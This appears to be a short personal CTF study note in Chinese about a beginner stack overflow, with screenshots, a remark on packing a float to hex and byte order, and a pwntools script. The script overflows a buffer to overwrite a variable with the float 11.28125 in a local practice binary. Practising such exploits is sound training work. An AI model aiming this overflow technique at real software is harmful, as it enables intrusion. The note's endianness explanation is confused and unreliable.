
![Pasted image 20260303160610.png](<../pictures/Pasted image 20260303160610.png>)

![Pasted image 20260303161312.png](<../pictures/Pasted image 20260303161312.png>)

小数转hex：

```python
import struct
struct.pack('<f', 11.28125).encode('hex')
```
**hex会反转，所以要输出正确的小端序的hex，应该用大端序的pack，也就是>f，这样反转后的hex才是小端序，注意！！！**

```python
from pwn import *
import struct

context(arch='amd64', os='linux')
context.log_level = 'debug'

p = process('./c')
# gdb.attach(p, 'b *0x40069D')

p.recvuntil(b'number.\n')

payload = b'a' * (0x30 - 0x4) + struct.pack('<f', 11.28125)

p.sendline(payload)
p.interactive()

```